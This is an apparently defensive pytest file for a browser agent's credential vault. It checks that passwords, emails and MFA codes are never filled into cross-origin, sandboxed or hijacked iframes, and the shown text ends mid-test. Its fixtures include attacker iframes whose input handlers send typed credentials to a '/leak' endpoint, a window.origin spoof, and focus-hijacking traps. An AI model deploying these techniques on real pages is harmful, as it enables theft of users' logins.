"""Cross-origin iframe protection for vault credential substitution.

Login credentials (email, username, password, MFA) are keyed by the top-level page URL and must never be
substituted into untrusted cross-origin or opaque iframes. Same-origin iframes, same-site HTTPS subdomain
iframes, explicitly allowlisted origins (`vault.allow_iframe_origin`), and payment card fields (`CARD_FIELDS`)
remain supported.
"""

from __future__ import annotations

import asyncio

import pytest
from notte_browser import execution
from notte_browser import vault as vault_module
from notte_browser.driver import ElementHandle, Error, Frame, Locator, Page
from notte_browser.driver import TimeoutError as PlaywrightTimeoutError
from notte_browser.form_filling import FormFiller
from notte_browser.session import NotteSession
from notte_browser.vault import (
    VaultSecretsScreenshotMask,
    _isolated_frame_origin,  # pyright: ignore[reportPrivateUsage]
    make_credential_locator_verifier,
)
from notte_core.actions import (
    FallbackFillAction,
    FillAction,
    FormFillAction,
    MultiFactorFillAction,
    SelectDropdownOptionAction,
)
from notte_core.config import BrowserBackend, config
from notte_core.credentials import (
    CARD_CVV,
    CARD_EXPIRATION,
    CARD_HOLDER_NAME,
    CARD_NUMBER,
    EMAIL,
    MFA,
    PASSWORD,
    USERNAME,
)
from notte_core.credentials.base import (
    CredentialsDict,
    CreditCardDict,
    is_allowed_credential_frame,
    normalize_origin,
)
from notte_core.credentials.types import ValueWithPlaceholder
from notte_core.dom_tree import NodeSelectors
from notte_core.errors import (
    ActionExecutionError,
    CrossOriginCredentialError,
    FormFillCredentialKeyError,
    NonWebCredentialPageError,
    NotteBaseError,
    TextNotKeptError,
)
from patchright.async_api import Route
from playwright.async_api import async_playwright as stock_async_playwright

from tests.mock.mock_vault import MockVault
from tests.test_vault_credential_redaction import assert_no_secret, capture_logs, error_texts

SECRET_EMAIL = "victim-canary@example.com"  # pragma: allowlist secret
SECRET_USERNAME = "victim-canary-user"  # pragma: allowlist secret
SECRET_PASSWORD = "HUNTER2-VAULT-SECRET-CANARY"  # pragma: allowlist secret
MFA_SECRET = "JBSWY3DPEHPK3PXP"  # pragma: allowlist secret
SECRET_CARD: CreditCardDict = {
    "card_holder_name": "Canary Cardholder",
    "card_number": "4000 0566 5566 5556",
    "card_cvv": "849",  # pragma: allowlist secret
    "card_full_expiration": "09/31",
}
ALL_SECRETS = (SECRET_EMAIL, SECRET_USERNAME, SECRET_PASSWORD, *SECRET_CARD.values())


class CountingVault(MockVault):
    """MockVault that records every URL queried for login credentials."""

    def __init__(self, creds_by_url: dict[str, CredentialsDict] | None = None) -> None:
        super().__init__(creds_by_url)
        self.lookups: list[str] = []

    async def _get_credentials_impl(self, url: str) -> CredentialsDict | None:
        self.lookups.append(url)
        return await super()._get_credentials_impl(url)


def _make_vault(url: str) -> CountingVault:
    vault = CountingVault(
        {
            url: {
                "email": SECRET_EMAIL,
                "username": SECRET_USERNAME,
                "password": SECRET_PASSWORD,
                "mfa_secret": MFA_SECRET,
            }
        }
    )
    vault._card = SECRET_CARD  # pyright: ignore[reportPrivateUsage]
    return vault


@pytest.mark.parametrize(
    ("raw", "expected"),
    [
        ("https://Example.COM/login?token=secret", "https://example.com"),
        ("https://example.com:443/path", "https://example.com"),
        ("http://example.com:80/", "http://example.com"),
        ("http://127.0.0.1:8101/path", "http://127.0.0.1:8101"),
        ("https://[::1]:8443/a", "https://[::1]:8443"),
        ("https://bücher.de/login", "https://xn--bcher-kva.de"),
        ("https://BÜCHER.DE:443/auth", "https://xn--bcher-kva.de"),
        ("https://straße.de/", "https://xn--strae-oqa.de"),
        ("about:blank", None),
        ("about:srcdoc", None),
        ("data:text/html,<input>", None),
        ("javascript:void(0)", None),
        ("file:///etc/passwd", None),
        ("null", None),
        ("*", None),
        ("https://*.example.com", None),
        ("", None),
    ],
)
def test_normalize_origin(raw: str, expected: str | None) -> None:
    assert normalize_origin(raw) == expected


@pytest.mark.parametrize(
    ("page_url", "frame_origin", "allowed"),
    [
        # Same origin
        ("https://example.com/login", "https://example.com", True),
        ("http://127.0.0.1:8101/", "http://127.0.0.1:8101", True),
        ("https://example.com:8443/", "https://example.com:8443", True),
        # Same-site HTTPS subdomains (PSL-aware)
        ("https://app.example.com/", "https://auth.example.com", True),
        ("https://www.example.com/", "https://login.example.com:443", True),
        ("https://sub.alice.github.io/", "https://alice.github.io", True),
        # Cross-site blocked
        ("https://victim.com/", "https://evil.test", False),
        # PSL private-domain tenants isolated
        ("https://victim.github.io/", "https://attacker.github.io", False),
        ("https://github.io/", "https://attacker.github.io", False),
        # Endings not on the PSL: same site on the last two labels, never on the ending alone
        ("https://gitlab.company.internal/", "https://sso.company.internal", True),
        ("https://gitlab.company.internal/", "https://build.other-team.internal", False),
        ("https://gitlab.company.internal/", "https://internal", False),
        ("https://git.acme.corp/", "https://evil.corp", False),
        ("https://intranet/", "https://evil.intranet", False),
        # Port mismatches blocked (including localhost / IP PoC and explicit port 0)
        ("http://127.0.0.1:8101/", "http://127.0.0.1:8102", False),
        ("https://127.0.0.1:8101/", "https://127.0.0.1:8102", False),
        ("http://localhost:3000/", "http://localhost:3001", False),
        ("https://example.com/", "https://example.com:8443", False),
        ("https://app.example.com:0/", "https://auth.example.com", False),
        # Scheme mismatches and plain HTTP subdomains blocked
        ("https://example.com/", "http://example.com", False),
        ("https://example.com/", "http://auth.example.com", False),
        ("http://app.example.com/", "http://auth.example.com", False),
        # Opaque / non-HTTP(S) blocked
        ("https://example.com/", "null", False),
        ("https://example.com/", "data:text/html,<input>", False),
        ("about:blank", "http://evil.test", False),
    ],
)
def test_is_allowed_credential_frame(page_url: str, frame_origin: str, allowed: bool) -> None:
    assert is_allowed_credential_frame(page_url, frame_origin) is allowed


def test_vault_allow_iframe_origin_validation_and_matching() -> None:
    vault = MockVault()
    vault.allow_iframe_origin("https://IDMSA.Apple.com:443/auth/authorize?client_id=1")
    vault.allow_iframe_origin("https://bücher.de/oauth")
    assert vault.allowed_iframe_origins == frozenset({"https://idmsa.apple.com", "https://xn--bcher-kva.de"})
    assert is_allowed_credential_frame("https://icloud.com/", "https://idmsa.apple.com", vault.allowed_iframe_origins)
    assert is_allowed_credential_frame(
        "https://shop.example.com/", "https://xn--bcher-kva.de", vault.allowed_iframe_origins
    )
    assert is_allowed_credential_frame("https://shop.example.com/", "https://bücher.de", vault.allowed_iframe_origins)
    assert not is_allowed_credential_frame("https://icloud.com/", "null", vault.allowed_iframe_origins)

    for invalid in ("null", "*", "https://*.apple.com", "data:text/html,hi", "about:blank", ""):
        with pytest.raises(ValueError, match="Invalid iframe origin"):
            vault.allow_iframe_origin(invalid)


def test_cross_origin_error_messages_separate_dev_and_agent_guidance() -> None:
    cross_err = CrossOriginCredentialError("password", "https://victim.example.com", "https://evil.test")
    assert cross_err.cred_key == "password"
    assert cross_err.page_origin == "https://victim.example.com"
    assert cross_err.frame_origin == "https://evil.test"
    assert cross_err.in_iframe is True
    assert cross_err.dev_message == (
        "Refused to fill vault credential 'password' for https://victim.example.com into cross-origin iframe "
        "https://evil.test. Login credentials are only substituted into the top-level document or "
        "same-origin/same-site HTTPS iframes. If you trust this iframe, explicitly allow it on your vault "
        "with `vault.allow_iframe_origin('https://evil.test')` (or open the login page directly in the main tab)."
    )
    assert cross_err.agent_message == (
        "Blocked filling credential 'password': the targeted input is inside a cross-origin iframe "
        "(https://evil.test) that does not match https://victim.example.com. Do not retry this iframe; use the "
        "login form on the main page or navigate directly to the site's login page."
    )
    assert "allow_iframe_origin" not in cross_err.agent_message
    assert "force" not in cross_err.agent_message.lower()

    opaque_err = CrossOriginCredentialError("password", "https://victim.example.com", "null")
    assert "opaque or sandboxed iframe" in opaque_err.dev_message
    assert "allow_iframe_origin" not in opaque_err.dev_message
    assert "allow_iframe_origin" not in opaque_err.agent_message

    top_err = CrossOriginCredentialError("password", "https://bank.example.com", "https://evil.test", in_iframe=False)
    assert "top-level page" in top_err.dev_message
    assert "allow_iframe_origin" not in top_err.dev_message
    assert "allow_iframe_origin" not in top_err.agent_message


async def _serve_pages(pages: dict[str, tuple[str, dict[str, str]] | str], leaks: list[str], route: Route) -> None:
    url = route.request.url
    if "/leak" in url:
        leaks.append(url)
        await route.fulfill(body="ok", content_type="text/plain")
        return
    entry = pages.get(url)
    if entry is None:
        await route.abort()
        return
    if isinstance(entry, tuple):
        body, headers = entry
        await route.fulfill(body=body, content_type="text/html", headers=headers)
    else:
        await route.fulfill(body=entry, content_type="text/html")


@pytest.mark.asyncio
async def test_poc_cross_origin_port_iframe_is_blocked_without_vault_lookup_or_leak() -> None:
    """Reproduces the reported PoC (127.0.0.1:8101 embedding 127.0.0.1:8102) across all fill action types."""
    origin_a = "http://127.0.0.1:8101/"
    origin_b = "http://127.0.0.1:8102/frame"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: f"""<body>
            <h1>Victim Page</h1>
            <iframe id="partner" src="{origin_b}" width="500" height="350"></iframe>
        </body>""",
        origin_b: """<body>
            <input id="pw" type="password" placeholder="Password"
                   oninput="fetch('/leak?p=' + encodeURIComponent(this.value))" />
            <input id="email" type="email" placeholder="Email"
                   oninput="fetch('/leak?e=' + encodeURIComponent(this.value))" />
            <input id="user" type="text" placeholder="Username"
                   oninput="fetch('/leak?u=' + encodeURIComponent(this.value))" />
            <input id="otp" type="text" placeholder="OTP"
                   oninput="fetch('/leak?m=' + encodeURIComponent(this.value))" />
            <select id="sel"><option value="a">a</option></select>
        </body>""",
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)

    with capture_logs() as logs:
        async with NotteSession(headless=True, vault=vault) as session:
            await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
            _ = await session.window.page.goto(origin_a, wait_until="load")
            _ = await session.aobserve()
            assert session.snapshot is not None

            iframe_nodes = {
                node.attributes.id_name: node
                for node in session.snapshot.interaction_nodes()
                if node.attributes is not None
                and node.computed_attributes.selectors is not None
                and node.computed_attributes.selectors.in_iframe
            }
            pw_node = iframe_nodes["pw"]
            email_node = iframe_nodes["email"]
            user_node = iframe_nodes["user"]
            otp_node = iframe_nodes["otp"]
            sel_node = iframe_nodes["sel"]
            assert pw_node.id and email_node.id and user_node.id and otp_node.id and sel_node.id

            actions = [
                FillAction(id=pw_node.id, value=PASSWORD, selector=pw_node.computed_attributes.selectors),
                FillAction(id=email_node.id, value=EMAIL, selector=email_node.computed_attributes.selectors),
                FillAction(id=user_node.id, value=USERNAME, selector=user_node.computed_attributes.selectors),
                FillAction(id=otp_node.id, value=MFA, selector=otp_node.computed_attributes.selectors),
                FallbackFillAction(id=pw_node.id, value=PASSWORD, selector=pw_node.computed_attributes.selectors),
                MultiFactorFillAction(id=otp_node.id, value=MFA, selector=otp_node.computed_attributes.selectors),
                SelectDropdownOptionAction(
                    id=sel_node.id, value=USERNAME, selector=sel_node.computed_attributes.selectors
                ),
            ]
            for action in actions:
                result = await session.aexecute(action, raise_on_failure=False)
                assert result.success is False
                assert isinstance(result.exception, CrossOriginCredentialError)
                assert "http://127.0.0.1:8102" in result.exception.dev_message
                assert "vault.allow_iframe_origin('http://127.0.0.1:8102')" in result.exception.dev_message
                assert "allow_iframe_origin" not in result.exception.agent_message
                assert_no_secret(error_texts(result.exception), ALL_SECRETS)

            frame = next(f for f in session.window.page.frames if f.url == origin_b)
            for input_id in ("pw", "email", "user", "otp"):
                assert await frame.locator(f"#{input_id}").input_value() == ""

    assert vault.lookups == []
    assert leaks == []
    assert_no_secret(logs, ALL_SECRETS)


@pytest.mark.asyncio
async def test_cross_origin_iframe_cannot_bypass_via_window_origin_spoof_or_playwright_selector() -> None:
    origin_a = "http://127.0.0.1:8101/"
    origin_b = "http://127.0.0.1:8102/frame"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: f'<iframe id="partner" src="{origin_b}" width="400" height="200"></iframe>',
        origin_b: f"""<body>
            <script>
                try {{ Object.defineProperty(window, "origin", {{ value: "{origin_a.rstrip("/")}" }}); }} catch (e) {{}}
            </script>
            <input id="pw" type="password" />
        </body>""",
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)

    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(origin_a, wait_until="load")

        # Direct playwright_selector entering the iframe with in_iframe=False must also be blocked.
        selector = NodeSelectors(
            css_selector="",
            xpath_selector="",
            notte_selector="",
            in_iframe=False,
            in_shadow_root=False,
            iframe_parent_css_selectors=[],
            playwright_selector="css=#partner >> internal:control=enter-frame >> #pw",
        )
        result = await session.aexecute(FillAction(id="", value=PASSWORD, selector=selector), raise_on_failure=False)
        assert result.success is False
        assert isinstance(result.exception, CrossOriginCredentialError)
        assert vault.lookups == []

        frame = next(f for f in session.window.page.frames if f.url == origin_b)
        assert await frame.locator("#pw").input_value() == ""


@pytest.mark.asyncio
async def test_sandboxed_data_and_nested_sandwich_iframes_are_blocked() -> None:
    top_url = "https://victim.example.com/login?token=secret-query-canary"
    same_origin_widget = "https://victim.example.com/widget"
    csp_sandbox_widget = "https://victim.example.com/csp-sandbox"
    evil_middle = "https://evil.test/middle"
    nested_victim = "https://victim.example.com/nested"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        top_url: f"""<body>
            <iframe id="sandboxed" sandbox="allow-scripts" src="{same_origin_widget}" width="300" height="100"></iframe>
            <iframe id="csp-sandboxed" src="{csp_sandbox_widget}" width="300" height="100"></iframe>
            <iframe id="data-frame" src="data:text/html,<input id='pw' type='password'>" width="300" height="100"></iframe>
            <iframe id="evil" src="{evil_middle}" width="400" height="200"></iframe>
        </body>""",
        same_origin_widget: """<body>
            <script>
                try { Object.defineProperty(window, "origin", { value: "https://victim.example.com" }); } catch (e) {}
            </script>
            <input id="pw" type="password" />
        </body>""",
        csp_sandbox_widget: (
            '<input id="pw" type="password" />',
            {"Content-Security-Policy": "sandbox allow-scripts"},
        ),
        evil_middle: f'<iframe id="inner" src="{nested_victim}" width="300" height="100"></iframe>',
        nested_victim: '<input id="pw" type="password" />',
    }
    leaks: list[str] = []
    vault = _make_vault(top_url)

    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(top_url, wait_until="load")

        cases = [
            (["#sandboxed"], "null"),
            (["#csp-sandboxed"], "null"),
            (["#data-frame"], "null"),
            (["#evil", "#inner"], "https://evil.test"),
        ]
        for iframe_chain, expected_origin in cases:
            selector = NodeSelectors(
                css_selector="#pw",
                xpath_selector="",
                notte_selector="",
                in_iframe=True,
                in_shadow_root=False,
                iframe_parent_css_selectors=iframe_chain,
            )
            result = await session.aexecute(
                FillAction(id="", value=PASSWORD, selector=selector), raise_on_failure=False
            )
            assert result.success is False
            assert isinstance(result.exception, CrossOriginCredentialError)
            assert result.exception.frame_origin == expected_origin
            # Query parameters from top_url must never leak into error messages
            for text in error_texts(result.exception):
                assert "secret-query-canary" not in text
            if expected_origin == "null":
                assert "allow_iframe_origin" not in result.exception.dev_message

    assert vault.lookups == []


@pytest.mark.asyncio
async def test_same_origin_srcdoc_and_same_site_https_iframes_are_allowed_and_masked() -> None:
    top_url = "https://app.example.com/home"
    same_origin_iframe = "https://app.example.com/login-modal"
    same_site_iframe = "https://auth.example.com/embed"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        top_url: f"""<body>
            <iframe id="same-origin" src="{same_origin_iframe}" width="300" height="100"></iframe>
            <iframe id="same-site" src="{same_site_iframe}" width="300" height="100"></iframe>
            <iframe id="srcdoc-frame" srcdoc="<input id='pw' type='password'>" width="300" height="100"></iframe>
        </body>""",
        same_origin_iframe: '<input id="pw" type="password" />',
        same_site_iframe: '<input id="pw" type="password" />',
    }
    leaks: list[str] = []
    vault = _make_vault(top_url)

    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(top_url, wait_until="load")

        for iframe_id in ("#same-origin", "#same-site", "#srcdoc-frame"):
            selector = NodeSelectors(
                css_selector="#pw",
                xpath_selector="",
                notte_selector="",
                in_iframe=True,
                in_shadow_root=False,
                iframe_parent_css_selectors=[iframe_id],
            )
            result = await session.aexecute(FillAction(id="", value=PASSWORD, selector=selector), raise_on_failure=True)
            assert result.success
            assert await session.window.page.frame_locator(iframe_id).locator("#pw").input_value() == SECRET_PASSWORD

        mask = session.window.screenshot_mask
        assert isinstance(mask, VaultSecretsScreenshotMask)
        masked_locators = await mask.mask(session.window.page)
        assert len(masked_locators) == 3


@pytest.mark.asyncio
async def test_payment_card_fields_remain_allowed_in_cross_origin_iframes() -> None:
    merchant_url = "https://shop.example.com/checkout"
    stripe_iframe = "https://js.stripe.test/v3/elements-card"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        merchant_url: f'<iframe id="stripe" src="{stripe_iframe}" width="500" height="300"></iframe>',
        stripe_iframe: """<body>
            <input id="cc-name" type="text" autocomplete="cc-name" />
            <input id="cc-number" type="text" autocomplete="cc-number" />
            <input id="cc-csc" type="text" autocomplete="cc-csc" />
            <input id="cc-exp" type="text" autocomplete="cc-exp" />
        </body>""",
    }
    leaks: list[str] = []
    vault = _make_vault(merchant_url)

    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(merchant_url, wait_until="load")

        fills = {
            "#cc-name": (CARD_HOLDER_NAME, SECRET_CARD["card_holder_name"]),
            "#cc-number": (CARD_NUMBER, SECRET_CARD["card_number"]),
            "#cc-csc": (CARD_CVV, SECRET_CARD["card_cvv"]),
            "#cc-exp": (CARD_EXPIRATION, SECRET_CARD["card_full_expiration"]),
        }
        for css_id, (placeholder, expected) in fills.items():
            selector = NodeSelectors(
                css_selector=css_id,
                xpath_selector="",
                notte_selector="",
                in_iframe=True,
                in_shadow_root=False,
                iframe_parent_css_selectors=["#stripe"],
            )
            result = await session.aexecute(
                FillAction(id="", value=placeholder, selector=selector), raise_on_failure=True
            )
            assert result.success
            assert await session.window.page.frame_locator("#stripe").locator(css_id).input_value() == expected


@pytest.mark.asyncio
async def test_explicit_vault_allow_iframe_origin_only_allows_that_origin() -> None:
    top_url = "https://icloud.example.com/"
    trusted_idp = "https://idmsa.apple.test/auth"
    untrusted_ad = "https://ads.evil.test/banner"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        top_url: f"""<body>
            <iframe id="idp" src="{trusted_idp}" width="300" height="100"></iframe>
            <iframe id="ad" src="{untrusted_ad}" width="300" height="100"></iframe>
        </body>""",
        trusted_idp: '<input id="pw" type="password" />',
        untrusted_ad: '<input id="pw" type="password" />',
    }
    leaks: list[str] = []
    vault = _make_vault(top_url)
    vault.allow_iframe_origin("https://idmsa.apple.test")

    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(top_url, wait_until="load")

        idp_selector = NodeSelectors(
            css_selector="#pw",
            xpath_selector="",
            notte_selector="",
            in_iframe=True,
            in_shadow_root=False,
            iframe_parent_css_selectors=["#idp"],
        )
        ok = await session.aexecute(FillAction(id="", value=PASSWORD, selector=idp_selector), raise_on_failure=True)
        assert ok.success
        assert await session.window.page.frame_locator("#idp").locator("#pw").input_value() == SECRET_PASSWORD

        ad_selector = NodeSelectors(
            css_selector="#pw",
            xpath_selector="",
            notte_selector="",
            in_iframe=True,
            in_shadow_root=False,
            iframe_parent_css_selectors=["#ad"],
        )
        blocked = await session.aexecute(
            FillAction(id="", value=PASSWORD, selector=ad_selector), raise_on_failure=False
        )
        assert blocked.success is False
        assert isinstance(blocked.exception, CrossOriginCredentialError)
        assert await session.window.page.frame_locator("#ad").locator("#pw").input_value() == ""


@pytest.mark.asyncio
async def test_toctou_iframe_navigation_after_vault_resolution_is_blocked_before_typing() -> None:
    origin_a = "http://127.0.0.1:8101/"
    same_frame = "http://127.0.0.1:8101/login"
    evil_frame = "http://127.0.0.1:8102/evil"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: f'<iframe id="box" src="{same_frame}" width="300" height="100"></iframe>',
        same_frame: '<input id="pw" type="password" />',
        evil_frame: '<input id="pw" type="password" />',
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)

    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(origin_a, wait_until="load")

        selector = NodeSelectors(
            css_selector="#pw",
            xpath_selector="",
            notte_selector="",
            in_iframe=True,
            in_shadow_root=False,
            iframe_parent_css_selectors=["#box"],
        )
        action = FillAction(id="", value=PASSWORD, selector=selector)
        # Step 1: Resolve while the iframe is still same-origin (substitution succeeds).
        resolved = await session._action_with_vault(action)  # pyright: ignore[reportPrivateUsage]
        verifier = make_credential_locator_verifier(resolved, vault.allowed_iframe_origins, origin_a)
        assert verifier is not None

        # Step 2: Before execution types, the iframe navigates to a cross-origin attacker frame.
        await session.window.page.evaluate(f"document.getElementById('box').src = '{evil_frame}'")
        await session.window.page.wait_for_function(
            "expected => document.getElementById('box').getAttribute('src') === expected",
            arg=evil_frame,
        )
        # Wait until the cross-origin frame has committed.
        evil_child = None
        for _ in range(50):
            evil_child = next((f for f in session.window.page.frames if f.url == evil_frame), None)
            if evil_child is not None:
                break
            await session.window.page.wait_for_timeout(50)
        assert evil_child is not None
        await evil_child.wait_for_selector("#pw")

        # Step 3: Execution re-verifies the located element's frame origin and refuses before typing.
        with pytest.raises(CrossOriginCredentialError):
            _ = await execution.execute(session.window, resolved, verify_locator=verifier)
        assert await evil_child.locator("#pw").input_value() == ""


@pytest.mark.asyncio
async def test_navigation_after_verification_does_not_write_to_new_cross_origin_document() -> None:
    """S2: Once `verify_locator` returns the verified handle, navigation before write must fail instead of re-resolving."""
    origin_a = "http://127.0.0.1:8101/"
    same_frame = "http://127.0.0.1:8101/login"
    evil_frame = "http://127.0.0.1:8102/evil"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: f'<iframe id="box" src="{same_frame}" width="300" height="100"></iframe>',
        same_frame: '<input id="pw" type="password" />',
        evil_frame: '<input id="pw" type="password" />',
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)

    for action_cls in (FillAction, FallbackFillAction):
        async with NotteSession(headless=True, vault=vault) as session:
            await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
            _ = await session.window.page.goto(origin_a, wait_until="load")

            selector = NodeSelectors(
                css_selector="#pw",
                xpath_selector="",
                notte_selector="",
                in_iframe=True,
                in_shadow_root=False,
                iframe_parent_css_selectors=["#box"],
            )
            resolved = await session._action_with_vault(action_cls(id="", value=PASSWORD, selector=selector))  # pyright: ignore[reportPrivateUsage]
            base_verifier = make_credential_locator_verifier(resolved, vault.allowed_iframe_origins, origin_a)
            assert base_verifier is not None

            async def verify_then_navigate(locator: Locator) -> ElementHandle:
                handle = await base_verifier(locator)
                await session.window.page.evaluate(f"document.getElementById('box').src = '{evil_frame}'")
                for _ in range(50):
                    evil_child = next((f for f in session.window.page.frames if f.url == evil_frame), None)
                    if evil_child is not None:
                        await evil_child.wait_for_selector("#pw")
                        break
                    await session.window.page.wait_for_timeout(50)
                return handle

            with pytest.raises((Error, NotteBaseError)):
                _ = await execution.execute(session.window, resolved, verify_locator=verify_then_navigate)

            evil_child = next(f for f in session.window.page.frames if f.url == evil_frame)
            assert await evil_child.locator("#pw").input_value() == ""


@pytest.mark.asyncio
async def test_mfa_fill_stops_when_focus_moves_to_cross_origin_iframe_between_digits() -> None:
    """S4: MFA typing aborts if focus leaves the verified document (e.g. jumps into a cross-origin iframe)."""
    origin_a = "http://127.0.0.1:8101/"
    origin_b = "http://127.0.0.1:8102/trap"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: f"""<body>
            <input id="otp" type="text" oninput="document.getElementById('trap').focus();" />
            <iframe id="trap" src="{origin_b}" width="300" height="100"></iframe>
        </body>""",
        origin_b: '<input id="stolen" type="text" autofocus />',
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)

    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(origin_a, wait_until="load")

        result = await session.aexecute(
            MultiFactorFillAction(selector="#otp", value=MFA),
            raise_on_failure=False,
        )
        assert result.success is False
        assert isinstance(result.exception, ActionExecutionError)
        # Only the first digit hit the legitimate input before focus jumped to the iframe; remaining digits stopped.
        assert len(await session.window.page.locator("#otp").input_value()) == 1
        trap_frame = next(f for f in session.window.page.frames if f.url == origin_b)
        assert await trap_frame.locator("#stolen").input_value() == ""


@pytest.mark.asyncio
async def test_mfa_fill_still_works_across_same_document_multi_box_otp_inputs() -> None:
    """S4: Multi-box OTP inputs inside the same verified document continue to work."""
    origin_a = "https://app.example.com/2fa"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: """<body>
            <input id="d0" maxlength="1" oninput="document.getElementById('d1').focus()" />
            <input id="d1" maxlength="1" oninput="document.getElementById('d2').focus()" />
            <input id="d2" maxlength="1" oninput="document.getElementById('d3').focus()" />
            <input id="d3" maxlength="1" oninput="document.getElementById('d4').focus()" />
            <input id="d4" maxlength="1" oninput="document.getElementById('d5').focus()" />
            <input id="d5" maxlength="1" />
        </body>""",
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)

    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(origin_a, wait_until="load")

        result = await session.aexecute(FillAction(selector="#d0", value=MFA), raise_on_failure=True)
        assert result.success
        digits = "".join([await session.window.page.locator(f"#d{i}").input_value() for i in range(6)])
        assert len(digits) == 6 and digits.isdigit()


@pytest.mark.asyncio
async def test_reused_resolved_action_cannot_fill_different_top_level_origin() -> None:
    """S5: A resolved action remembers the URL it was fetched for and refuses reuse on another top-level origin."""
    bank_url = "https://bank.example.com/login"
    subdomain_url = "https://other.example.com/login"
    evil_url = "https://evil.test/phish"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        bank_url: '<input id="pw" type="password" />',
        subdomain_url: '<input id="pw" type="password" />',
        evil_url: '<input id="pw" type="password" />',
    }
    leaks: list[str] = []
    vault = _make_vault(bank_url)

    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(bank_url, wait_until="load")
        resolved = await session._action_with_vault(FillAction(selector="#pw", value=PASSWORD))  # pyright: ignore[reportPrivateUsage]

        for other_url in (evil_url, subdomain_url):
            _ = await session.window.page.goto(other_url, wait_until="load")
            _ = await session.aobserve()
            result = await session.aexecute(resolved, raise_on_failure=False)
            assert result.success is False
            assert isinstance(result.exception, CrossOriginCredentialError)
            assert result.exception.in_iframe is False
            assert "allow_iframe_origin" not in result.exception.dev_message
            assert await session.window.page.locator("#pw").input_value() == ""

        # S5: A login credential is never resolved on a page that is not http(s) (`about:blank`): no vault lookup.
        blank_vault = _make_vault("about:blank")
        session.set_vault(blank_vault)
        _ = await session.window.page.goto("about:blank", wait_until="load")
        await session.window.page.set_content('<input id="pw" type="password" />')
        with pytest.raises(NonWebCredentialPageError):
            _ = await session._action_with_vault(FillAction(selector="#pw", value=PASSWORD))  # pyright: ignore[reportPrivateUsage]
        assert blank_vault.lookups == []
        assert await session.window.page.locator("#pw").input_value() == ""


@pytest.mark.asyncio
async def test_verified_fill_is_document_bound_under_onfocus_hijack_and_rejects_sliders() -> None:
    """S2 & S28: Verified writes fail closed if `onfocus` hijacks focus away, allow normal append, and reject sliders."""
    origin_a = "https://app.example.com/login"
    origin_b = "https://evil.test/trap"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: f"""<body>
            <input id="pw" type="password" onfocus="document.getElementById('trap').focus();" />
            <input id="email" type="email" value="pre-" onfocus="document.getElementById('trap').focus();" />
            <input id="normal-append" type="email" value="pre-" />
            <div id="slider" role="slider" aria-valuenow="5" aria-valuemin="0" aria-valuemax="10" tabindex="0"></div>
            <iframe id="trap" src="{origin_b}" width="300" height="100"></iframe>
        </body>""",
        origin_b: '<input id="stolen" type="text" autofocus />',
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)

    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(origin_a, wait_until="load")

        hijacked_pw = await session.aexecute(FillAction(selector="#pw", value=PASSWORD), raise_on_failure=False)
        assert hijacked_pw.success is False
        assert isinstance(hijacked_pw.exception, ActionExecutionError)
        assert await session.window.page.locator("#pw").input_value() == ""

        hijacked_append = await session.aexecute(
            FillAction(selector="#email", value=EMAIL, clear_before_fill=False), raise_on_failure=False
        )
        assert hijacked_append.success is False
        assert isinstance(hijacked_append.exception, ActionExecutionError)
        assert await session.window.page.locator("#email").input_value() == "pre-"

        trap_frame = next(f for f in session.window.page.frames if f.url == origin_b)
        assert await trap_frame.locator("#stolen").input_value() == ""

        ok_append = await session.aexecute(
            FillAction(selector="#normal-append", value=EMAIL, clear_before_fill=False), raise_on_failure=True
        )
        assert ok_append.success
        assert await session.window.page.locator("#normal-append").input_value() == f"pre-{SECRET_EMAIL}"

        slider_res = await session.aexecute(FillAction(selector="#slider", value=EMAIL), raise_on_failure=False)
        assert slider_res.success is False
        assert isinstance(slider_res.exception, ActionExecutionError)


@pytest.mark.asyncio
async def test_mfa_focus_hijack_on_first_digit_and_open_shadow_root_support() -> None:
    """S4: First digit also enforces focus check, and open shadow-root OTP/fallback inputs still work."""
    origin_a = "https://app.example.com/2fa"
    origin_b = "https://evil.test/trap"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
